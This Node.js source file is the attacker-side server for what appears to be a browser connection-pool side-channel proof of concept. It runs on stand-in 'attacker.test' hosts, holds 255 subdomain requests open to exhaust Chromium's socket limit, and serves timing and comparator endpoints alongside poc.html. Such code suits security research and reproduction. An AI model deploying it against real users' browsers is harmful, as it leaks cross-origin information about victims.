const http = require('node:http');
const fs = require('node:fs');
const path = require('node:path');

const PORT = Number.parseInt(process.env.PORT || '80', 10);
const SOCKETLIMIT = 255;
const CLOCK_DELAY_MS = 500;
const HOLD_TIMEOUT_MS = 120000;
const ATTACKER_HOST = 'attacker.test';
const BLOCKER_HOST = 'sleep1234.attacker.test';
const COMPARATOR_HOST = 'ajjjjjjj.attacker.test';
const LOW_CLOCK_HOST = '00000000000000000000.attacker.test';
const INDEX_HTML = fs.readFileSync(path.join(__dirname, 'public', 'index.html'));
const POC_HTML = fs.readFileSync(path.join(__dirname, 'public', 'poc.html'));
const HOLDER_HOSTS = new Set(Array.from({ length: SOCKETLIMIT }, (_, index) => `sleep${index}.attacker.test`));

function hostOf(req) {
  return String(req.headers.host || '').toLowerCase().split(':')[0];
}

function send(res, status, headers, body = '') {
  const payload = Buffer.isBuffer(body) ? body : Buffer.from(String(body));
  res.writeHead(status, {
    'Content-Length': payload.length,
    ...headers
  });
  res.end(payload);
}

function hold(req, res) {
  const timer = setTimeout(() => {
    send(res, 204, {
      'Cache-Control': 'no-store'
    });
  }, HOLD_TIMEOUT_MS);

  req.once('close', () => {
    clearTimeout(timer);
  });
}

function delayedClock(res) {
  setTimeout(() => {
    send(res, 204, {
      'Cache-Control': 'no-store'
    });
  }, CLOCK_DELAY_MS);
}

function handleRequest(req, res) {
  const host = hostOf(req);
  const url = new URL(req.url, `http://${host || ATTACKER_HOST}`);

  if (host === ATTACKER_HOST && req.method === 'GET' && url.pathname === '/') {
    send(res, 200, {
      'Cache-Control': 'no-store',
      'Content-Type': 'text/html; charset=utf-8'
    }, INDEX_HTML);
    return;
  }

  if (host === ATTACKER_HOST && req.method === 'GET' && url.pathname === '/poc.html') {
    send(res, 200, {
      'Cache-Control': 'no-store',
      'Content-Type': 'text/html; charset=utf-8'
    }, POC_HTML);
    return;
  }

  if (host === ATTACKER_HOST && req.method === 'GET' && url.pathname === '/favicon.ico') {
    send(res, 204, {
      'Cache-Control': 'no-store'
    });
    return;
  }

  if ((HOLDER_HOSTS.has(host) || host === BLOCKER_HOST) && req.method === 'GET' && url.pathname === '/sleep1234') {
    hold(req, res);
    return;
  }

  if (host === COMPARATOR_HOST && req.method === 'GET' && url.pathname === '/ajjjjjjj') {
    // A 204 completes the network request but does not commit an iframe
    // document in Chromium, so the PoC's `load` observer never fires.
    send(res, 200, {
      'Cache-Control': 'no-store',
      'Content-Type': 'text/html; charset=utf-8'
    }, '<!doctype html><title>comparator</title>');
    return;
  }

  if (host === LOW_CLOCK_HOST && req.method === 'GET' && url.pathname === '/ssleep/500') {
    delayedClock(res);
    return;
  }

  if (url.pathname === '/healthz') {
    send(res, 200, {
      'Cache-Control': 'no-store',
      'Content-Type': 'text/plain; charset=utf-8'
    }, 'ok\n');
    return;
  }

  send(res, 404, {
    'Cache-Control': 'no-store',
    'Content-Type': 'text/plain; charset=utf-8'
  }, 'not found\n');
}

function createServer() {
  const activeRequests = new Set();
  const sockets = new Set();
  const trace = (event, extra = {}) => {
    console.info(JSON.stringify({
      event,
      activeRequests: activeRequests.size,
      distinctSockets: sockets.size,
      ...extra
    }));
  };
  const server = http.createServer((req, res) => {
    activeRequests.add(res);
    trace('request-open', { host: hostOf(req), path: req.url });
    let closed = false;
    const finish = (reason) => {
      if (closed) return;
      closed = true;
      activeRequests.delete(res);
      trace('request-close', { host: hostOf(req), path: req.url, reason });
    };
    res.once('finish', () => finish('finish'));
    res.once('close', () => finish('close'));
    handleRequest(req, res);
  });
  server.on('connection', (socket) => {
    sockets.add(socket);
    trace('socket-open');
    socket.once('close', () => {
      sockets.delete(socket);
      trace('socket-close');
    });
  });
  const watchdog = setInterval(() => trace('watchdog'), 5000);
  watchdog.unref();
  server.once('close', () => clearInterval(watchdog));
  server.maxConnections = 1024;
  server.requestTimeout = 0;
  server.headersTimeout = 0;
  server.keepAliveTimeout = 0;
  return server;
}

if (require.main === module) {
  createServer().listen(PORT, '0.0.0.0');
}

module.exports = {
  CLOCK_DELAY_MS,
  COMPARATOR_HOST,
  HOLDER_HOSTS,
  LOW_CLOCK_HOST,
  SOCKETLIMIT,
  createServer,
  handleRequest
};
